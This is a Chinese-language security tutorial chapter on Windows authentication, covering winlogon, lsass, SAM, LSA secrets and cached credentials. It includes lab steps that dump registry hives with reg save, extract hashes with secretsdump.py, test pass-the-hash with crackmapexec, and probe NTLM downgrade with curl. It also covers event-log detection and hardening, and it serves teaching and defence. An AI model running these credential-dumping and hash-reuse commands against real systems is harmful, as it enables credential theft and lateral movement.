Windows 认证：从 Winlogon 到 lsass
========================================

本节导学
----------------------------------------
学完这一节，你能画出一次 Windows 登录从输入口令到拿到访问令牌的完整链路，能说清 SAM、LSA 机密、缓存凭据三者分别存了什么、谁能读，能在实验机上导出并验证本地散列，也能用事件日志回看一次登录的每一步。
前置知识：SMB 与 NTLM 报文（见 ``ntlm``）、域内票据体系（见 ``kerberos``）、访问控制列表（见 ``model``）。
工作中的位置：拿到一台 Windows 的本地管理员之后，第一件事就是判断凭据在哪、能不能复用；蓝队侧则是盯住 4624、4672、4768 这几条事件。

原理：三个进程，一次换令牌
----------------------------------------
Windows 认证是一条固定流水线，口令只在内存里短暂存在，最终产物是访问令牌。

- ``winlogon.exe``：负责登录界面（注销、重启、锁屏后显示），接收用户输入，把凭据交给 LSA。
- ``lsass.exe``：本地安全授权子系统进程，负责把明文口令派生成散列、与 SAM 比对、生成访问令牌，并缓存凭据。
- ``SAM`` 与 ``SECURITY`` 注册表配置单元：前者存本地账号的散列，后者存 LSA 机密（服务账号口令、机器账号口令、缓存凭据）。

类比：前台（winlogon）只负责登记来访者姓名，保安室（lsass）核对名单（SAM）后发一张门禁卡（令牌），此后所有门都由卡决定，不再问名字。所以"拿到卡"比"知道名字"有用得多。
因果链：口令必须被派生为散列才能比对 → 散列与令牌都必须在内存或磁盘上存在 → 能读到它们的人就能绕过口令 → 于是凭据窃取的目标从"猜口令"变成"读内存与读注册表"。

分类与判断
----------------------------------------
按登录类型分四类，判据看事件日志的登录类型字段：

- 交互式登录（类型 2）：本机键盘登录，凭据在 lsass 中派生，成功后生成令牌。
- 网络登录（类型 3）：SMB、HTTP 等远程认证，走 NTLM 或 Kerberos，不落地交互式会话。
- 批处理与服务登录（类型 4、5）：服务账号凭据常以明文或可逆加密存放在 LSA 机密里。
- 远程交互（类型 10）：RDP 登录，凭据可能被持久化在会话中。

按凭据存储位置分三类，判据看能不能读到：

- SAM：本地账号散列，位于 ``%SystemRoot%\system32\config\sam``，注册表路径 ``HKEY_LOCAL_MACHINE\SAM\SAM``。
- LSA 机密：服务账号口令、机器账号口令、默认口令，位于 ``HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets``。
- 缓存凭据：域账号在本机的可离线校验散列，默认缓存 10 个，位于 ``HKEY_LOCAL_MACHINE\SECURITY\Cache``。

按认证协议分两类：本地走 NTLM 与 SAM，域内走 Kerberos 与域控；SPNEGO 负责在两者之间协商。

前置知识速查
----------------------------------------
- 令牌与特权：``whoami /priv`` 看当前令牌特权，``whoami /groups`` 看组与其完整性级别。
- 散列位置：``reg save hklm\sam sam.hiv`` 与 ``reg save hklm\system system.hiv``，两者必须成对才有意义。
- 缓存凭据数量：``reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v CachedLogonsCount``。
- SPNEGO：``Negotiate`` 头表示"先试 Kerberos，不行退 NTLM"，是 Web 侧观察认证类型的入口；示例主机名用 ``web01.example.com``，实测换成 TARGET。
- 事件 ID：4624 登录成功、4625 失败、4672 授予特殊特权、4768 请求 TGT、4769 请求服务票据。

观察与实验
----------------------------------------
准备：一台实验用 Windows 主机（虚拟机即可），以本地管理员身份操作，所有导出文件放在隔离目录并事后删除。

第一步：确认当前身份与令牌
----------------------------------------
::

    whoami /all
    whoami /priv
    klist

应看到：``whoami /all`` 输出用户名、SID、所属组与特权列表。若看到 ``SeDebugPrivilege``、``SeBackupPrivilege`` 处于启用状态，说明当前令牌已具备读取 lsass 内存或备份注册表的能力，后续步骤都成立；若只有普通用户组，则先解决提权。

第二步：导出一份可离线校验的散列
----------------------------------------
最稳妥的方式是备份注册表配置单元，再用解析工具还原。

::

    reg save hklm\sam C:\lab\sam.hiv
    reg save hklm\system C:\lab\system.hiv
    reg save hklm\security C:\lab\security.hiv
    # 解析：把成对的 sam/system 交给 secretsdump
    secretsdump.py -sam C:\lab\sam.hiv -system C:\lab\system.hiv LOCAL

应看到：输出形如 ``USER:1001:aad3b435b51404eeaad3b435b51404ee:NTHASH:::``。前一段是 LM 散列，固定尾巴说明系统已禁用 LM 或口令超过 14 位；后一段是 NTLM 散列，可以直接用于复用。

第三步：验证散列可用性
----------------------------------------
::

    # 用导出的 NTLM 散列对同机做一次网络登录
    crackmapexec smb TARGET -u USER -H NTHASH --local-auth

应看到：``[+] TARGET \USER NTHASH`` 表示散列有效且账号在该机可用。若失败，先确认账号是否启用、是否被策略禁止网络登录。

第四步：观察一次登录的完整事件链
----------------------------------------
::

    # 在实验机上查最近的交互式登录与特权授予
    wevtutil qe Security /q:"*[System[(EventID=4624)]]" /c:5 /f:text
    wevtutil qe Security /q:"*[System[(EventID=4672)]]" /c:5 /f:text

应看到：4624 里 ``Logon Type: 2`` 表示交互式，``Logon Type: 3`` 表示网络登录；4672 只在管理员级别登录时出现，并列出被授予的特权。把这两条事件与用户名、来源 IP 对齐，就能还原"谁在什么时候以什么方式登录"。

第五步：SPNEGO 与 Web 侧认证观察
----------------------------------------
::

    # 不带凭据访问，看服务端要求哪种认证
    curl -sI 'http://TARGET/' | grep -i 'www-authenticate'
    # 带 Negotiate 走一次，观察凭证协商
    curl -s -i --negotiate -u : 'http://TARGET/'

应看到：``WWW-Authenticate: Negotiate`` 表示支持 SPNEGO，此时若客户端能拿到 Kerberos 票据就走票据，取不到就退回 NTLM。如果响应里同时出现 ``NTLM``，说明该服务允许降级，是抓取 Net-NTLM 散列的机会。

第六步：缓存凭据与 LSA 机密
----------------------------------------
::

    # 缓存凭据可用于离线校验域账号口令，读取需要 SYSTEM 权限
    reg query "HKLM\SECURITY\Cache" /s
    # 用工具解析 LSA 机密（实验机自建环境）
    secretsdump.py -security C:\lab\security.hiv -system C:\lab\system.hiv LOCAL

应看到：缓存条目对应 ``mscash2`` 散列，可离线爆破域账号口令；LSA 机密里常出现服务账号明文口令与机器账号口令，这是从本地管理员扩散到域的关键材料。

常见攻击面与判读
----------------------------------------
- 凭据落地：SAM、LSA 机密、缓存凭据、DPAPI 主密钥。判据是能否导出并用工具解析出可用散列。
- 令牌滥用：``SeImpersonate``、``SeAssignPrimaryToken`` 可借服务模拟提权。判据是 ``whoami /priv`` 中出现这些特权。
- 内存读取：lsass 中保存派生凭据。判据是能打开进程并 dump，且未开启 Credential Guard。
- 协议降级：服务允许 NTLM 回退。判据是 ``WWW-Authenticate`` 同时列出 Negotiate 与 NTLM。
- 默认配置：本地管理员账号同名同口令跨主机复用。判据是同一散列在多台主机都能登录。
- 日志盲区：只采集 4625 不采集 4672。判据是提权动作在日志中无迹可查。

加固
----------------------------------------
- 开启 Credential Guard 与 LSA 保护，禁止非 PPL 进程读取 lsass 内存。
- 部署 LAPS 让本地管理员口令随机化，切断跨主机散列复用。
- 关闭 NTLM 出站、强制 SMB 签名与 EPA，减少降级与中继面。
- 限制缓存凭据数量（``CachedLogonsCount`` 调小），禁止服务账号使用交互式登录权限。
- 集中采集 4624、4625、4672、4688、4768、4769，并对"同账号多主机登录""异常时段提权"设规则。
- 关闭不必要的 ``SeDebugPrivilege``、``SeBackupPrivilege``，并按最小权限重构服务账号。

常见坑
----------------------------------------
- 现象：``reg save`` 报拒绝访问。原因：当前令牌不是管理员或未启用备份特权，先确认 ``whoami /priv``。
- 现象：只有 sam 没有 system，解析失败。原因：SAM 的散列需要用 system 里的启动密钥解密，两者必须成对。
- 现象：散列导出了但登录失败。原因：账号被禁用、口令已改，或目标只允许 Kerberos。
- 现象：4624 里没有你期待的登录。原因：审计策略未开启"登录/注销"审核，需要先打开审核项。
- 现象：拿到本地管理员仍读不到域信息。原因：本地管理员不等于域权限，需要先找域内凭据再横向。

练习
----------------------------------------
1. 在实验机导出 SAM 与 SYSTEM，解析出本地账号散列，并说明 LM 段固定尾巴的含义。
2. 登录一次后查 4624 与 4672，写出"用户—类型—特权"三列对照。
3. 对比开启与关闭 Credential Guard 时 lsass 的可读性差异。
4. 用 ``curl --negotiate`` 观察 SPNEGO 协商，判断服务端是否允许 NTLM 降级。
5. 组合题：目标启用了 LAPS 但保留一个老服务账号，设计一条从本地管理员到域内权限的路径并给出检测点。

小结
----------------------------------------
原理：口令只在 lsass 中短暂派生，最终由令牌决定权限；能读散列与令牌就等于能登录。
判据：散列可导出、令牌有特权、协议允许降级，三者占一即可推进。
动作：先看身份与特权，再导凭据、验可用性，最后用事件日志对齐时间线。

参考链接
----------------------------------------
- `Microsoft LSA 认证包 <https://learn.microsoft.com/en-us/windows/win32/secauthn/lsa-authentication-packages>`_
- `Microsoft 登录与认证事件审计 <https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/advanced-security-audit-policy-settings>`_
- `Microsoft Credential Guard 概述 <https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/>`_
- `MITRE ATT&CK T1003 OS Credential Dumping <https://attack.mitre.org/techniques/T1003/>`_